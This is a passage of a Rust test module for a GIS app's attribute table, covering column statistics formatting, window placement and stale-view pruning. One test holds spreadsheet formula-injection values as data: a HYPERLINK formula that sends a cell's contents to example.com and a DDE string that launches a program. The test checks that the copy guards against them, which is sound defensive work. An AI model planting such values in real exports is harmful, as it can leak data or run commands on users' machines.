        assert_eq!(stats_coverage(&none), "All 4 rows", "nothing left out: as before");
        let numbers = json!({"kind": "number", "count": 3, "nulls": 1, "skipped": 0, "sum": 12000.5, "mean": 4000.1667, "min": 2.0, "max": 6.0, "stdDev": 1.5});
        let lines = stats_lines(&numbers);
        assert_eq!(lines.iter().find(|(n, _, _)| n == "Sum").map(|l| l.1.as_str()), Some("12,000.5"));
        assert!(lines.iter().all(|(n, _, _)| n != "Not numbers"));
        let text = json!({"kind": "text", "count": 3, "nulls": 0, "distinct": 2, "min": "a", "max": "b"});
        let names: Vec<String> = stats_lines(&text).into_iter().map(|l| l.0).collect();
        assert_eq!(names, ["Count", "Empty", "Distinct", "Minimum", "Maximum"]);
    }

    /// A count made here, not off the frame, is kept for the window too: the answer is not dropped.
    #[test]
    fn statistics_counted_at_once_are_kept_for_the_window() {
        let mut app = RustGisApp::with_sample();
        let id = app.session.map().layers.first().map(|l| l.id).unwrap();
        let ds = &app.session.map().layer(id).unwrap().dataset;
        let num = ds.fields.iter().find(|f| f.ty.is_numeric()).map(|f| f.name.clone()).expect("a number field");
        assert!(app.table_stats_kept().is_none());
        ask_statistics(&mut app, json!({"layer": id, "field": num}));
        let kept = app.table_stats_kept().expect("kept at once");
        assert_eq!(kept["field"], num);
    }

    /// Statistics… on a column answers in a window that names the rows it covers and shows the sum.
    #[test]
    fn the_statistics_window_shows_the_column_sum() {
        let mut app = RustGisApp::with_sample();
        let id = app.session.map().layers.first().map(|l| l.id).unwrap();
        let ds = &app.session.map().layer(id).unwrap().dataset;
        let num = ds.fields.iter().find(|f| f.ty.is_numeric()).map(|f| f.name.clone()).expect("a number field");
        let rows = ds.features.len();
        app.session.table_layer = Some(id);
        let answer = app.run("table.statistics", json!({"layer": id, "field": num})).unwrap();
        let sum = fmt_stat(answer["sum"].as_f64().unwrap());
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        assert!(app.table.stats.is_some(), "the answer is kept for the window");
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(4);
        assert!(h.query_by_label(&sum).is_some(), "the sum {sum} is shown");
        assert!(h.query_by_label(&format!("All {} rows", fmt_stat(rows as f64))).is_some());
        // Closing the table drops the window.
        h.state_mut().session.table_layer = None;
        h.run_steps(2);
        assert!(h.state().table.stats.is_none());
    }

    const STATISTICS: &str = "column_statistics";
    const DATES: &str = "convert_dates";
    const SHORTCUTS: &str = "shortcut_editor";

    /// The app with the table of a layer of dates as text open.
    fn dates_harness() -> egui_kittest::Harness<'static, RustGisApp> {
        let mut app = RustGisApp::with_sample();
        let mut ds = Dataset::new("Parcels", rustgis_engine::data::GeometryType::Point, fields(&["opened"]));
        ds.push(None, vec![V::Text("03/05/2026".into())]);
        app.session.table_layer = Some(app.session.map_mut().add_dataset(ds));
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(4);
        h
    }

    /// With the table in a window of its own inside the app, Calculate Field stays in front of it,
    /// and asked for again it keeps what was typed (#5572).
    #[test]
    fn calculate_field_stays_over_the_detached_table_and_keeps_what_was_typed() {
        let mut h = dates_harness();
        h.state_mut().table.window.out = true;
        h.run_steps(4);
        let layer = h.state().session.table_layer.unwrap();
        let open = json!({"name": "calculateField", "layer": layer});
        h.state_mut().run("ui.dialog", open.clone()).unwrap();
        h.run_steps(4);
        h.state_mut().dialogs.text = "typed".into();

        let id = |name: egui::Id| egui::LayerId::new(egui::Order::Middle, name);
        let dialog = id(egui::Id::unique(("dialog", "calculateField")));
        let table = id(egui::Id::unique(("detached_window", "table")));
        // What a click on the table's window does.
        h.ctx.move_to_top(table);
        h.run_steps(4);
        let at = h.ctx.memory(|m| m.area_rect(dialog.id)).expect("the dialog was drawn").center();
        assert_eq!(h.ctx.layer_id_at(at), Some(dialog), "the dialog is under the table");

        h.state_mut().run("ui.dialog", open.clone()).unwrap();
        h.run_steps(4);
        assert_eq!(h.state().dialogs.text, "typed");

        // An unrelated window opened while the table is detached stays in front of Calculate Field,
        // and asking for Calculate Field again brings it back forward without losing the draft.
        open_window(&mut h, SHORTCUTS);
        let shortcuts = id(egui::Id::unique(SHORTCUTS));
        let top_of = |h: &egui_kittest::Harness<'static, RustGisApp>, a: egui::LayerId, b: egui::LayerId| {
            h.ctx.memory(|m| m.layer_ids().filter(|&l| l == a || l == b).last())
        };
        assert_eq!(top_of(&h, dialog, shortcuts), Some(shortcuts), "unrelated window stays over Calculate Field");

        h.state_mut().run("ui.dialog", open).unwrap();
        h.run_steps(4);
        assert_eq!(top_of(&h, dialog, shortcuts), Some(dialog), "re-requesting brings Calculate Field forward");
        assert_eq!(h.state().dialogs.text, "typed");
    }

    /// Replacing a standalone table in place (same numeric id, new live instance) resets an open
    /// Calculate Field dialog when asked for again instead of keeping the old table's draft.
    #[test]
    fn replaced_standalone_table_resets_calculate_field_draft() {
        let mut app = RustGisApp::with_sample();
        let make = |field: &str| {
            let mut ds = Dataset::new("Summary", rustgis_engine::data::GeometryType::None, fields(&[field]));
            ds.push(None, vec![V::Text("a".into())]);
            ds
        };
        let id = app.session.project.put_table(make("old_col"));
        let open = json!({"name": "calculateField", "table": id});
        app.run("ui.dialog", open.clone()).unwrap();
        assert_eq!(app.dialogs.a, "old_col");
        app.dialogs.text = "draft".into();

        // Asking again on the same live table keeps the draft and sets forward.
        app.run("ui.dialog", open.clone()).unwrap();
        assert_eq!(app.dialogs.text, "draft");
        assert!(app.dialogs.forward);

        // Replacing the table keeps its id but gives it a new instance_id.
        let replaced = app.session.project.put_table(make("new_col"));
        assert_eq!(replaced, id);
        app.run("ui.dialog", open).unwrap();
        assert_eq!(app.dialogs.a, "new_col");
        assert!(app.dialogs.text.is_empty());
    }

    /// Opens one of the three windows as a user does: from the column's menu, or Settings.
    fn open_window(h: &mut egui_kittest::Harness<'static, RustGisApp>, window: &str) {
        let item = match window {
            STATISTICS => "Statistics…",
            DATES => "Convert to Date",
            _ => {
                h.state_mut().run("ui.customizeShortcuts", Value::Null).unwrap();
                h.run_steps(4);
                return;
            }
        };
        // The column's header, below the windows that name the field too.
        let header = h.query_all_by_label("opened").max_by(|a, b| a.rect().min.y.total_cmp(&b.rect().min.y)).unwrap();
        header.click_secondary();
        h.run_steps(2);
        h.get_by_label(item).click();
        h.run_steps(4);
    }

    fn close_windows(h: &mut egui_kittest::Harness<'static, RustGisApp>) {
        let app = h.state_mut();
        (app.table.stats, app.table.dates, app.ui.shortcut_editor.open) = (None, None, false);
        h.run_steps(2);
    }

    /// Column Statistics, Convert Field to Dates and Keyboard Shortcuts open near the middle of the
    /// app, not over the Project button and Save. Dragged, each opens again where it was left (#5417).
    #[test]
    fn windows_open_near_the_middle_and_again_where_they_were_left() {
        let mut h = dates_harness();
        let middle = h.ctx.content_rect().center();
        let place = |h: &egui_kittest::Harness<'static, RustGisApp>, window: &str| {
            h.ctx.memory(|m| m.area_rect(egui::Id::unique(window))).expect("the window was drawn")
        };
        let opened = [STATISTICS, DATES, SHORTCUTS].map(|window| {
            open_window(&mut h, window);
            let at = place(&h, window);
            close_windows(&mut h);
            (window, at)
        });
        let away: Vec<_> = opened.iter().filter(|(_, at)| at.center().distance(middle) > 60.0).collect();
        assert!(away.is_empty(), "not near {middle:?}: {away:?}");
        for (window, at) in opened {
            open_window(&mut h, window);
            let title = at.center_top() + vec2(0.0, 12.0);
            crate::panes::tests::drag_layer(&mut h, title, title + vec2(-250.0, -120.0));
            h.run_steps(2);
            let left = place(&h, window);
            assert!(left.center().distance(at.center()) > 200.0, "{window} was dragged from {at:?} to {left:?}");
            close_windows(&mut h);
            open_window(&mut h, window);
            let again = place(&h, window);
            assert!(again.center().distance(left.center()) < 2.0, "{window} left at {left:?} opened at {again:?}");
            close_windows(&mut h);
        }
    }

    /// Statistics… or Convert to Date chosen again while its window is open behind another brings
    /// it to the front (#5417).
    #[test]
    fn a_columns_window_asked_for_again_comes_to_the_front() {
        let front = |asked: &str, other: &str| {
            let mut h = dates_harness();
            for window in [asked, other, asked] {
                open_window(&mut h, window);
            }
            let both = [asked, other].map(egui::Id::unique);
            h.ctx.memory(|m| m.layer_ids().map(|l| l.id).filter(|id| both.contains(id)).last())
        };
        let seen = [front(STATISTICS, DATES), front(DATES, STATISTICS)];
        assert_eq!(seen, [STATISTICS, DATES].map(|window| Some(egui::Id::unique(window))));
    }

    /// A whole-number sum from 1e15 up to 2^53 is grouped, not in scientific form, and the copy
    /// holds the digits the window rounds.
    #[test]
    fn a_whole_sum_from_1e15_is_grouped_and_the_copy_keeps_the_digits() {
        let whole = json!({"kind": "number", "count": 2, "nulls": 0, "skipped": 0, "sum": 2e15, "mean": 1e15,
            "min": 1, "max": 1999999999999999_i64, "stdDev": 0.5});
        let lines = stats_lines(&whole);
        let of = |n: &str| lines.iter().find(|l| l.0 == n).map(|l| (l.1.clone(), l.2.clone()));
        assert_eq!(of("Sum"), Some(("2,000,000,000,000,000".to_string(), json!(2e15).to_string())));
        assert_eq!(of("Mean").map(|l| l.0).as_deref(), Some("1,000,000,000,000,000"));
        let decimal = json!({"kind": "number", "count": 2, "nulls": 0, "skipped": 0, "sum": 12345.678, "mean": 0.1234567,
            "min": 1.0, "max": 2.0, "stdDev": 0.5});
        let lines = stats_lines(&decimal);
        let of = |n: &str| lines.iter().find(|l| l.0 == n).map(|l| (l.1.clone(), l.2.clone()));
        assert_eq!(of("Sum"), Some(("12,345.68".to_string(), "12345.678".to_string())));
        assert_eq!(of("Mean"), Some(("0.123457".to_string(), "0.1234567".to_string())));
    }

    #[test]
    fn a_tab_or_line_break_in_a_text_value_keeps_one_copied_line_per_statistic() {
        let text = json!({"kind": "text", "count": 2, "nulls": 0, "distinct": 2, "min": "a\tb", "max": "c\r\nd"});
        let lines = stats_lines(&text);
        let copied = stats_tsv(&lines, false);
        assert_eq!(copied.lines().count(), lines.len());
        assert!(copied.lines().all(|l| l.matches('\t').count() == 1), "{copied}");
        assert!(copied.contains("a b") && copied.contains("c  d"), "{copied}");
    }

    #[test]
    fn statistics_copy_guards_spreadsheet_formulas_and_keeps_ordinary_numbers() {
        let formula = r#"=HYPERLINK("https://example.com/?x="&A1,"Lake Baikal")"#;
        let text = json!({"kind": "text", "count": 3, "nulls": 0, "distinct": 3, "min": formula, "max": "+CMD|' /C calc'!A0"});
        let copied = stats_tsv(&stats_lines(&text), false);
        assert!(copied.contains(&format!("Minimum\t'{formula}")), "{copied}");
        assert!(copied.contains("Maximum\t'+CMD|' /C calc'!A0"), "{copied}");
        let leading_tab = json!({"kind": "text", "count": 2, "nulls": 0, "distinct": 2, "min": "\t=1+1", "max": "@SUM(A1)"});
        let copied = stats_tsv(&stats_lines(&leading_tab), false);
        assert!(copied.contains("Minimum\t' =1+1"), "{copied}");
        assert!(copied.contains("Maximum\t'@SUM(A1)"), "{copied}");
        let numbers = json!({"kind": "number", "count": 2, "nulls": 0, "skipped": 0, "sum": -0.123_456_789_012_345_66_f64,
            "mean": -21.25, "min": -9_007_199_254_740_993_i64, "max": 7.5, "stdDev": 28.75});
        let copied = stats_tsv(&stats_lines(&numbers), true);
        assert!(copied.contains("Sum\t-0.12345678901234566"), "{copied}");
        assert!(copied.contains("Minimum\t-9007199254740993"), "{copied}");
        assert!(copied.contains("Maximum\t7.5"), "{copied}");
    }

    #[test]
    fn whole_numbers_past_2_53_and_a_capped_distinct_count_are_shown_as_they_are() {
        assert_eq!(fmt_whole(9_007_199_254_740_993), "9,007,199,254,740,993");
        assert_eq!(fmt_whole(-1_234), "-1,234");
        assert_eq!(fmt_whole(0), "0");
        let numbers = json!({"kind": "number", "count": 2, "nulls": 0, "skipped": 0, "sum": 18_014_398_509_481_986_i64,
            "mean": 9.0e15, "min": 9_007_199_254_740_993_i64, "max": "170141183460469231731687303715884105727", "stdDev": 0.0});
        let lines = stats_lines(&numbers);
        let of = |n: &str| lines.iter().find(|l| l.0 == n).map(|l| l.1.clone());
        assert_eq!(of("Sum").as_deref(), Some("18,014,398,509,481,986"));
        assert_eq!(of("Minimum").as_deref(), Some("9,007,199,254,740,993"));
        assert_eq!(of("Maximum").as_deref(), Some("170,141,183,460,469,231,731,687,303,715,884,105,727"));
        // A text column's minimum is text, never regrouped as a number.
        let text =
            json!({"kind": "text", "count": 1, "nulls": 0, "distinct": 100000, "distinctCapped": true, "min": "12345", "max": "12345"});
        let lines = stats_lines(&text);
        assert_eq!(lines.iter().find(|l| l.0 == "Distinct").map(|l| l.1.as_str()), Some("more than 100,000"));
        assert_eq!(lines.iter().find(|l| l.0 == "Minimum").map(|l| l.1.as_str()), Some("12345"));
        let exact = json!({"kind": "text", "count": 1, "nulls": 0, "distinct": 5, "min": "a", "max": "b"});
        assert_eq!(stats_lines(&exact).iter().find(|l| l.0 == "Distinct").map(|l| l.1.as_str()), Some("5"));
    }

    /// The copy holds the counts as plain digits (a comma would read as a decimal in a spreadsheet),
    /// and a capped distinct count keeps "more than" with the digits plain.
    #[test]
    fn copied_counts_are_plain_digits() {
        let numbers = json!({"kind": "number", "count": 1234, "nulls": 1234, "skipped": 1234, "sum": 1.0, "mean": 1.0,
            "min": 1.0, "max": 1.0, "stdDev": 0.0});
        let lines = stats_lines(&numbers);
        let of = |n: &str| lines.iter().find(|l| l.0 == n).map(|l| (l.1.clone(), l.2.clone()));
        assert_eq!(of("Count"), Some(("1,234".to_string(), "1234".to_string())));
        assert_eq!(of("Empty"), Some(("1,234".to_string(), "1234".to_string())));
        assert_eq!(of("Not numbers"), Some(("1,234".to_string(), "1234".to_string())));
        let text = json!({"kind": "text", "count": 1, "nulls": 0, "distinct": 100000, "distinctCapped": true, "min": "a", "max": "b"});
        let lines = stats_lines(&text);
        let of = |n: &str| lines.iter().find(|l| l.0 == n).map(|l| (l.1.clone(), l.2.clone()));
        assert_eq!(of("Distinct"), Some(("more than 100,000".to_string(), "more than 100000".to_string())));
    }

    /// Statistics left from another project, map or layer instance are not shown.
    #[test]
    fn statistics_of_another_project_map_or_layer_are_not_kept() {
        let mut app = RustGisApp::with_sample();
        let id = app.session.map().layers.first().map(|l| l.id).unwrap();
        let field = app.session.map().layer(id).unwrap().dataset.fields.iter().find(|f| f.ty.is_numeric()).map(|f| f.name.clone()).unwrap();
        app.session.table_layer = Some(id);
        let answer = app.run("table.statistics", json!({"layer": id, "field": field})).unwrap();
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        let st = app.table.stats.as_ref().unwrap();
        assert!(st.of(&app, Some(id)), "the table it was run on");
        assert!(!st.of(&app, Some(id + 1000)), "another layer");
        assert!(!st.of(&app, None), "no table");
        let mut other_project = ColumnStats {
            layer: st.layer,
            instance: st.instance,
            opened: st.opened + 1,
            map: st.map,
            rows: st.rows.clone(),
            selection: st.selection.clone(),
            query: st.query.clone(),
            zones: st.zones.clone(),
            answer: Value::Null,
            forward: false,
        };
        assert!(!other_project.of(&app, Some(id)), "another project");
        other_project.opened = st.opened;
        other_project.map += 1;
        assert!(!other_project.of(&app, Some(id)), "another map");
        other_project.map = st.map;
        other_project.instance += 1;
        assert!(!other_project.of(&app, Some(id)), "a layer that took the id of another");
        // A project opened between two frames drops it with the views.
        app.session.opened += 1;
        prune_views(&mut app);
        assert!(app.table.stats.is_none());
    }

    /// A time zone set on the column can change which of its date-times is first: what was counted
    /// before isn't shown, however the zone was set.
    #[test]
    fn statistics_of_a_column_whose_time_zone_changed_are_not_kept() {
        use rustgis_engine::data::{Field, FieldType, GeometryType, Zone};
        let mut app = RustGisApp::with_sample();
        let ds =
            Dataset::new("log", GeometryType::Point, vec![Field::new("seen", FieldType::DateTime), Field::new("at", FieldType::DateTime)]);
        rustgis_engine::cmd::layer::add_dataset(&mut app.session, ds);
        let id = app.session.map().layer_by_name("log").map(|l| l.id).unwrap();
        let answer = app.run("table.statistics", json!({"layer": id, "field": "seen"})).unwrap();
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        // Another field's too: the definition query may read it.
        for field in [0, 1] {
            assert!(app.table.stats.as_ref().unwrap().of(&app, Some(id)));
            app.session.map_mut().layer_mut(id).unwrap().dataset.fields[field].zone = Zone::find("Asia/Tokyo");
            assert!(!app.table.stats.as_ref().unwrap().of(&app, Some(id)));
            app.session.map_mut().layer_mut(id).unwrap().dataset.fields[field].zone = None;
        }
    }

    /// Of two columns of one name, Statistics… counts the one chosen, by its place.
    #[test]
    fn statistics_of_a_second_column_of_the_same_name_count_that_column() {
        use rustgis_engine::data::{Field, FieldType, GeometryType};
        let mut app = RustGisApp::with_sample();
        let mut ds =
            Dataset::new("twins", GeometryType::Point, vec![Field::new("v", FieldType::Double), Field::new("v", FieldType::Double)]);
        ds.push(None, vec![V::Float(1.0), V::Float(100.0)]);
        rustgis_engine::cmd::layer::add_dataset(&mut app.session, ds);
        let id = app.session.map().layer_by_name("twins").map(|l| l.id).unwrap();
        let second = app.run("table.statistics", json!({"layer": id, "field": "v", "index": 1})).unwrap();
        assert_eq!((second["sum"].clone(), second["index"].clone()), (json!(100.0), json!(1)));
        let by_name = app.run("table.statistics", json!({"layer": id, "field": "v"})).unwrap();
        assert_eq!(by_name["sum"], 1.0, "by name alone, the first");
    }

    /// Statistics kept for a layer stop showing once a value is edited or a row is added: the
    /// window would otherwise keep a sum the layer no longer has.
    #[test]
    fn statistics_stop_showing_once_the_layers_rows_change() {
        use rustgis_engine::data::{FieldType, GeometryType};
        let mut app = RustGisApp::with_sample();
        let mut ds = Dataset::new("counted", GeometryType::Point, vec![Field::new("n", FieldType::Integer)]);
        ds.push(None, vec![V::Int(1)]);
        ds.push(None, vec![V::Int(2)]);
        let id = rustgis_engine::cmd::layer::add_dataset(&mut app.session, ds);
        let answer = app.run("table.statistics", json!({"layer": id, "field": "n"})).unwrap();
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        assert!(app.table.stats.as_ref().is_some_and(|s| s.of(&app, Some(id))), "kept while the rows are as counted");
        app.session.run("edit.setValue", &json!({"layer": id, "row": 0, "field": "n", "value": 7})).unwrap();
        assert!(app.table.stats.as_ref().is_some_and(|s| !s.of(&app, Some(id))), "an edited value changes the rows counted");
        let answer = app.run("table.statistics", json!({"layer": id, "field": "n"})).unwrap();
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        assert_eq!(app.table.stats.as_ref().map(|s| s.answer["sum"].clone()), Some(json!(9.0)), "counted again after the edit");
        let added = json!({"layer": id, "geometry": {"type": "Point", "coordinates": [1.0, 2.0]}, "attributes": {"n": 5}});
        app.session.run("edit.addFeature", &added).unwrap();
        assert!(app.table.stats.as_ref().is_some_and(|s| !s.of(&app, Some(id))), "an added row changes the rows counted");
    }

    #[test]
    fn selected_statistics_stop_matching_when_the_selection_changes() {
        use rustgis_engine::data::{FieldType, GeometryType};
        for selected in [false, true] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let mut ds = Dataset::new("counted", GeometryType::Point, vec![Field::new("n", FieldType::Integer)]);
            ds.push(None, vec![V::Int(1)]);
            ds.push(None, vec![V::Int(2)]);
            let id = rustgis_engine::cmd::layer::add_dataset(&mut app.session, ds);
            app.session.table_layer = Some(id);
            app.session.map_mut().layer_mut(id).unwrap().selection = vec![0];
            let answer = app.run("table.statistics", json!({"layer":id,"field":"n","selected":selected})).unwrap();
            statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
            assert!(app.table.stats.as_ref().unwrap().of(&app, Some(id)));
            app.session.map_mut().layer_mut(id).unwrap().selection = vec![1];
            let mut output = egui::Context::default().run_ui(Default::default(), |ui| show(&mut app, ui));
            output.textures_delta.clear();
            assert_eq!(app.table.stats.is_some(), !selected, "only the selected-row window closes");
        }
    }

    /// The count leaves out the rows the definition query hides, so the window stops matching once
    /// the query changes, as it does once the rows do.
    #[test]
    fn statistics_stop_matching_when_the_definition_query_changes() {
        use rustgis_engine::data::{FieldType, GeometryType};
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut ds = Dataset::new("counted", GeometryType::Point, vec![Field::new("n", FieldType::Integer)]);
        ds.push(None, vec![V::Int(1)]);
        ds.push(None, vec![V::Int(2)]);
        let id = rustgis_engine::cmd::layer::add_dataset(&mut app.session, ds);
        app.session.run("layer.definitionQuery", &json!({"layer": id, "where": "n > 1"})).unwrap();
        let answer = app.run("table.statistics", json!({"layer": id, "field": "n"})).unwrap();
        assert_eq!((answer["sum"].clone(), answer["hiddenByQuery"].clone()), (json!(2.0), json!(1)));
        statistics_landed(&mut app, crate::Landed::Ran(Ok(answer)));
        assert!(app.table.stats.as_ref().is_some_and(|s| s.of(&app, Some(id))), "kept while the query is as counted");
        app.session.run("layer.definitionQuery", &json!({"layer": id, "where": ""})).unwrap();
        assert!(app.table.stats.as_ref().is_some_and(|s| !s.of(&app, Some(id))), "a cleared query changes the rows counted");
    }

    /// Filter rows… and Selected only are each table's own (#5407): another table opens with all its
    /// rows, the first keeps what was typed for it, and Ctrl+Z in one's box doesn't bring back the
    /// other's text.
    #[test]
    fn each_table_keeps_its_own_filter_and_selected_only() {
        use egui::accesskit::Role;
        use egui_kittest::kittest::NodeT;
        let dataset = |name: &str, rows: [&str; 2]| {
            let mut ds = Dataset::new(name, rustgis_engine::data::GeometryType::Point, fields(&["Name"]));
            for row in rows {
                ds.push(None, vec![V::Text(row.into())]);
            }
            ds
        };
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let lakes = app.session.map_mut().add_dataset(dataset("Lakes", ["Ohrid", "Prespa"]));
        let countries = app.session.map_mut().add_dataset(dataset("Countries", ["Albania", "Greece"]));
        let rivers = app.session.project.add_table(dataset("Rivers", ["Drin", "Vardar"]));
        app.session.table_layer = Some(lakes);
        app.session.run("select.rows", &json!({"layer": lakes, "rows": [0], "mode": "new"})).unwrap();
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        type Table<'a> = egui_kittest::Harness<'a, RustGisApp>;
        let open = |h: &mut Table, layer: Option<u32>, table: Option<u32>| {
            h.state_mut().session.table_layer = layer;
            h.state_mut().session.table_standalone = table;
            h.run_steps(3);
        };
        let text = |h: &Table| h.get_by_role(Role::TextInput).value().unwrap_or_default();
        let only = |h: &Table| h.get_by_label("Selected only").accesskit_node().toggled() == Some(egui::accesskit::Toggled::True);
        let rows = |h: &Table| -> Vec<&str> {
            let all = ["Ohrid", "Prespa", "Albania", "Greece", "Drin", "Vardar"];
            all.into_iter().filter(|name| h.query_by_label(name).is_some()).collect()
        };
        h.run_steps(3);
        h.get_by_role(Role::TextInput).click();
        h.run_steps(2);
        h.event(egui::Event::Text("ohr".into()));
        h.run_steps(2);
        h.get_by_label("Selected only").click();
        h.run_steps(3);
        assert_eq!((text(&h).as_str(), only(&h), rows(&h)), ("ohr", true, vec!["Ohrid"]));

        // Another layer's table in its place, then a standalone table's: all their rows.
        open(&mut h, Some(countries), None);
        assert_eq!((text(&h).as_str(), only(&h), rows(&h)), ("", false, vec!["Albania", "Greece"]));
        h.get_by_role(Role::TextInput).click();
        h.run_steps(2);
        h.key_press_modifiers(egui::Modifiers::COMMAND, egui::Key::Z);
        h.run_steps(2);
        assert_eq!(text(&h), "", "Undo has nothing of the lakes' box");
        open(&mut h, None, Some(rivers));
        assert_eq!((text(&h).as_str(), only(&h), rows(&h)), ("", false, vec!["Drin", "Vardar"]));

        // Closed and opened again, the first table is as it was left.
        open(&mut h, None, None);
        open(&mut h, Some(lakes), None);
        assert_eq!((text(&h).as_str(), only(&h), rows(&h)), ("ohr", true, vec!["Ohrid"]));

        // Another project forgets them.
        let (project, _) = rustgis_engine::Project::default().saved_text(None).unwrap();
        h.state_mut().open_peer_text(&project).unwrap();
        assert!(h.state().table.views.is_empty());
    }

    /// Replacing the project via `open_peer_text` prunes stale column views from the previous project.
    #[test]
    fn peer_project_replacement_prunes_stale_table_views() {
        let mut app = RustGisApp::with_sample();
        prune_views(&mut app);
        let layer = app.session.map().layers.iter().find(|l| l.name == "Countries").unwrap();
        let mut v = TableView::default();
        v.hide(&layer.dataset.fields, 0);
        app.table.views.insert(ViewKey::Layer(layer.instance_id()), v);
        assert_eq!(app.table.views.len(), 1);

        let (text, _) = rustgis_engine::Project::default().saved_text(None).unwrap();
        app.open_peer_text(&text).unwrap();
        assert!(app.table.views.is_empty(), "open_peer_text must prune stale table views");
    }

    /// Attribute table mutations (`edit.setValue`, `edit.delete`, `edit.addFeature`,
    /// `edit.deleteField`) must not run while the table pane holds an extra `Dataset` clone.
    #[test]
    fn attribute_table_drops_dataset_borrow_before_mutating_commands() {
        use rustgis_engine::data::{FieldType, GeometryType};
        use std::sync::{
            Arc,
            atomic::{AtomicUsize, Ordering},
        };

        let sample_ds = || {
            let mut ds = Dataset::new(
                "Parcels",
                GeometryType::Point,
                vec![Field::new("name", FieldType::Text), Field::new("code", FieldType::Integer)],
            );
            for i in 0..8 {
                ds.push(None, vec![V::Text(format!("Parcel {i}")), V::Int(i)]);
            }
            ds
        };

        // 1. Cell edit (`edit.setValue`): when a part is copied, only the Undo snapshot still holds the old rows (1): no extra table clone.
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let id = app.session.map_mut().add_dataset(sample_ds());
        app.session.table_layer = Some(id);
        app.session.map_mut().editing.settings.enabled = true;
        let ds_ref = &app.session.map().layer(id).unwrap().dataset;
        let fid0 = ds_ref.features[0].id;
        let schema = ds_ref.fields.clone();
        let key = ViewKey::Layer(app.session.map().layer(id).unwrap().instance_id());
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        h.state_mut().table.editing = Some(CellEdit::new(key, fid0, 0, "Parcel 0".into(), &schema, None));
        h.run_steps(2);
        h.event(egui::Event::Text("X".into()));
        h.run_steps(2);
        let weak = h.state().session.map().layer(id).unwrap().dataset.features.allocation_key();
        assert_eq!(weak.strong_count(), 1);
        let seen = Arc::new(AtomicUsize::new(0));
        let seen_c = Arc::clone(&seen);
        let weak_c = weak.clone();
        h.key_press(egui::Key::Enter);
        let ((), fired) = rustgis_engine::data::before_rows_copy(
            Box::new(move || {
                seen_c.store(weak_c.strong_count(), Ordering::SeqCst);
            }),
            || h.step(),
        );
        assert!(fired);
        assert_eq!(seen.load(Ordering::SeqCst), 1, "table::show must not hold an extra Dataset Arc across edit.setValue");
        h.run_steps(1);
        assert_eq!(h.state().session.map().layer(id).unwrap().dataset.value(0, 0).to_string(), "Parcel 0X");

        // 2. Toolbar Delete (`edit.delete`): only the Undo snapshot holds the old rows (1), no extra table clone.
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let id = app.session.map_mut().add_dataset(sample_ds());
        app.session.table_layer = Some(id);
        app.session.active_layer = Some(id);
        app.session.map_mut().editing.settings.enabled = true;
        app.session.map_mut().layer_mut(id).unwrap().selection = vec![0];
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        let weak = h.state().session.map().layer(id).unwrap().dataset.features.allocation_key();
        assert_eq!(weak.strong_count(), 1);
        let seen = Arc::new(AtomicUsize::new(0));
        let seen_c = Arc::clone(&seen);
        let weak_c = weak.clone();
        h.get_by_label("Delete selected rows").click();
        let ((), fired) = rustgis_engine::data::before_rows_copy(
            Box::new(move || {
                seen_c.store(weak_c.strong_count(), Ordering::SeqCst);
            }),
            || h.step(),
        );
        assert!(fired);
        assert_eq!(seen.load(Ordering::SeqCst), 1, "table::show must not hold an extra Dataset Arc across edit.delete");

        // 3. Standalone table Add row (`edit.addFeature`) and Delete Field (`edit.deleteField`).
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut tb_ds =
            Dataset::new("Notes", GeometryType::None, vec![Field::new("alpha", FieldType::Text), Field::new("beta", FieldType::Text)]);
        tb_ds.push(None, vec![V::Text("a".into()), V::Text("b".into())]);
        let tid = app.session.project.add_table(tb_ds);
        app.session.table_standalone = Some(tid);
        app.session.map_mut().editing.settings.enabled = true;
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        let weak = h.state().session.project.table(tid).unwrap().dataset.features.allocation_key();
        assert_eq!(weak.strong_count(), 1);
        let seen = Arc::new(AtomicUsize::new(0));
        let seen_c = Arc::clone(&seen);
        let weak_c = weak.clone();
        h.get_by_label("Add row").click();
        let ((), fired) = rustgis_engine::data::before_rows_copy(
            Box::new(move || {
                seen_c.store(weak_c.strong_count(), Ordering::SeqCst);
            }),
            || h.step(),
        );
        assert!(fired);
        assert_eq!(seen.load(Ordering::SeqCst), 1, "table::show must not hold an extra Dataset Arc across edit.addFeature");

        // Fresh table for Delete Field so Undo starts empty.
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut tb_ds =
